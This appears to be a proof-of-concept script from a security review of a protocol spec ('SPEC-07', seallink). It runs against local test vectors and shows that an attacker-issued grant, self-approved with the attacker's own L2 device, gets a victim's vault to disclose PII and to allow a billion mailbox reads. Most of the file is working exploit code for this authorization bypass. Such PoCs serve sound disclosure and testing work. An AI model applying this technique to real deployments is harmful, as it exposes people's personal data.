#!/usr/bin/env python3
"""PoC: SPEC-07 §3 Phase-2 (Contour A) PII disclosure is ADMITted for an attacker's
self-issued grant approved by the attacker's OWN L2 device, against the victim's vault.

SPEC-07 §3 (Phase 2 row) passes `trust_root_pin = grant.issuer` into verify_owner_command,
so the "holder L2 approval" gate is satisfied by whoever issues the grant. Nothing binds
grant.issuer / approval.owner to the vault's data subject (no target/resource, no local
trust-root comparison), so the vault cannot distinguish the real holder from any third party.

Baseline: vector `federation-contour-a-p256-l2-admit` (issuer id/alice, vault id/mail-host-a).
Attack:   fresh actor id/mallory builds a grant {issuer: id/mallory, executor: <same vault>,
          recipient: id/mallory-drop} + approve-pii-disclosure signed by Mallory's own L2
          device, with the SAME fields_sha256 the vault uses for Alice's PII.
"""
import argparse
import copy
import json
import sys

ap = argparse.ArgumentParser()
ap.add_argument("--repo", default=str(__import__("pathlib").Path(__file__).resolve().parents[2]))
a = ap.parse_args()
sys.path.insert(0, a.repo + "/tools")
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402
import build_security_suite as bss  # noqa: E402
import build_refusal_matrix as rm  # noqa: E402

cases = {c["id"]: c for c in json.load(open(a.repo + "/vectors/security-conformance.json"))["cases"]}
base = cases["federation-contour-a-p256-l2-admit"]

# ---- Baseline (legitimate holder id/alice) --------------------------------------------
case0 = copy.deepcopy(base)
vault = case0["inputs"]["grant"]["payload"]["executor"]
case0["inputs"]["policy"]["local_executor"] = copy.deepcopy(vault)  # vault pins its own identity
r0 = bss.execute_security_case(case0)
print("baseline (issuer id/alice, alice L2 device)         ->", r0)

# ---- Attack: id/mallory self-issues + self-approves against the SAME vault -------------
case = copy.deepcopy(base)
inp = case["inputs"]
chain = inp["chain"]
H = rm._h32
kp = rm._kp
m_own, m_gr, m_seal, m_dseal, m_dev = kp("poc-m-own"), kp("poc-m-grant"), kp("poc-m-seal"), kp("poc-m-dseal"), kp("poc-m-dev")
m_reg = {"txid": H("poc-mallory-reg"), "vout": 0}
m_owner_pol = {"kind": "key", "pk": m_own["comp"]}

# Mallory's own L2 device (bip340, presence declared, ceiling 2) with a live seal
dseal_pol = {"kind": "key", "pk": m_dseal["comp"]}
dseal_tx = H("poc-m-dseal-tx")
chain["txs"][dseal_tx] = {"confirmed_height": 749990, "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(dseal_pol)}}}
dev_head, dev_proofs = rm.make_salted_device_set(
    "id/mallory",
    [{"ceiling": 2, "key": m_dev["xonly"], "label": "mallory-l2", "presence": True,
      "seal": {"script_policy": dseal_pol, "txid": dseal_tx, "vout": 0}}],
)
m_man = rm.bind_sets_manifest(chain, "id/mallory", m_owner_pol, m_reg, device_head=dev_head,
                              extra_link={"grant": m_gr["xonly"]})

# Accomplice recipient (NOT in policy.trusted_peers)
drop_own = kp("poc-drop-own")
drop_reg = {"txid": H("poc-drop-reg"), "vout": 0}
chain["names"]["id/mallory-drop"] = sv.make_name_history(
    "id/mallory-drop", drop_reg, {"kind": "key", "pk": drop_own["comp"]}, {})

# Mallory's grant naming the victim's vault as concrete executor
gp = copy.deepcopy(inp["grant"]["payload"])
gp["issuer"] = {"name": "id/mallory", "owner_policy": m_owner_pol, "registration": m_reg,
                "role_policy": {"m": 1, "pks": [m_gr["xonly"]]}}
gp["recipient"] = {"mode": "name", "name": "id/mallory-drop",
                   "owner_policy": {"kind": "key", "pk": drop_own["comp"]}, "registration": drop_reg}
seal_pol = {"kind": "key", "pk": m_seal["comp"]}
seal_tx = H("poc-m-seal-tx")
gp["revocation"]["seal"] = {"script_policy": seal_pol, "txid": seal_tx, "vout": 0}
genv = sl.sign_envelope(gp, [m_gr["sk"]])
gid = sl.object_id(gp)
chain["txs"][seal_tx] = {
    "confirmed_height": 749995,
    "inputs": [sv.make_segwit_input(H("poc-m-fund"), 0)],
    "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(seal_pol)}, "1": {"script_pubkey_hex": rm._spk_hex(m_owner_pol)}},
}
iss_tx = H("poc-m-iss-tx")
iss_prep = {"genesis": gp["genesis"], "grant_content_addr": sl.content_addr(genv), "grant_id": gid, "type": "seallink-issuance/1"}
chain["txs"][iss_tx] = {
    "confirmed_height": 749998,
    "inputs": [sv.make_segwit_input(seal_tx, 1, witness_extra=[m_own["comp"]])],
    "opreturn_hex": sl.encode_opreturn(0x01, sl.signing_digest(iss_prep).hex(), 0x00).hex(),
    "outputs": {},
}
rm.normalize_chain_fixture(chain)

alice_fields = inp["peer_ctx"]["fields_sha256"]  # same selector the vault uses for the holder's PII
cmd = sl.sign_envelope({
    "arguments": {"fields_sha256": alice_fields, "grant_id": gid, "recipient_name": "id/mallory-drop", "route_mode": "direct"},
    "command": "approve-pii-disclosure", "exp": 1795220300, "genesis": gp["genesis"], "iat": 1795220000,
    "level": 2, "network": "main", "nonce": H("poc-m-l2-nonce"), "owner": "id/mallory",
    "target_executor": vault["name"], "type": "seallink-owner-command/1",
}, [m_dev["sk"]])

inp["grant"] = genv
inp["policy"]["local_executor"] = copy.deepcopy(vault)
inp["peer_ctx"] = {
    "phase": "pii_disclosure",
    "route_hops": [{"actor": "id/mallory-drop", "role": "counterparty"}],
    "approval_command": cmd,
    "device_proof": dev_proofs[0],
    "fields_sha256": alice_fields,
    "issuance_txid": iss_tx,
    "manifests": {sl.content_addr(m_man): m_man},
}
inp["journal"] = {"journal_id": H("poc-fed-attack-j")}
r1 = bss.execute_security_case(case)
print("attack   (issuer id/mallory, mallory's own L2 device) ->", r1)
print("  vault pinned by policy.local_executor:", vault["name"], vault["key"][:16] + "...")
print("  policy.trusted_peers:", inp["policy"].get("trusted_peers"), "(recipient id/mallory-drop not listed)")
print("  fields_sha256 identical to holder's request:", alice_fields == base["inputs"]["peer_ctx"]["fields_sha256"])

# ---- Same root cause in Phase 1: a trusted peer self-issues its own "bounded" screening grant ----
case_s = copy.deepcopy(case)
gps = copy.deepcopy(gp)
gps["capabilities"] = [{"action": "mail/read", "target": "mailbox:id/alice:work",
                        "quotas": [{"kind": "seallink/count", "resource": "mailbox:id/alice:work", "unit": "reads", "max": "1000000000", "window": "term"}]}]
gps["revocation"]["seal"] = {"script_policy": seal_pol, "txid": seal_tx, "vout": 0}
genv_s = sl.sign_envelope(gps, [m_gr["sk"]])
iss_prep_s = {"genesis": gps["genesis"], "grant_content_addr": sl.content_addr(genv_s), "grant_id": sl.object_id(gps), "type": "seallink-issuance/1"}
case_s["inputs"]["chain"]["txs"][iss_tx]["outputs"] = {k: v for k, v in case_s["inputs"]["chain"]["txs"][iss_tx]["outputs"].items()
                                                         if not v.get("script_pubkey_hex", "").startswith("6a")}
case_s["inputs"]["chain"]["txs"][iss_tx]["outputs"]["0"] = {"script_pubkey_hex": sl.encode_opreturn(0x01, sl.signing_digest(iss_prep_s).hex(), 0x00).hex(), "value_sat": 0}
case_s["inputs"]["chain"]["txs"][iss_tx].pop("opreturn_hex", None)
case_s["inputs"]["grant"] = genv_s
case_s["inputs"]["policy"] = {"trusted_peers": ["id/mallory-drop"], "local_executor": copy.deepcopy(vault)}
case_s["inputs"]["peer_ctx"] = {"phase": "screening", "peer_id": "id/mallory-drop", "issuance_txid": iss_tx}
case_s["inputs"]["journal"] = {"journal_id": H("poc-fed-scr-j")}
r2 = bss.execute_security_case(case_s)
print("phase-1 screening, peer self-issues 1e9-read screening grant via id/mallory ->", r2)

if r0 == ("ADMIT", None) and r1 == ("ADMIT", None):
    print("RESULT: CONFIRMED Phase-2 PII disclosure ADMITs an unrelated issuer's self-grant + self-L2-approval against the holder's vault (trust_root_pin = grant.issuer)")
else:
    print("RESULT: NOT CONFIRMED")
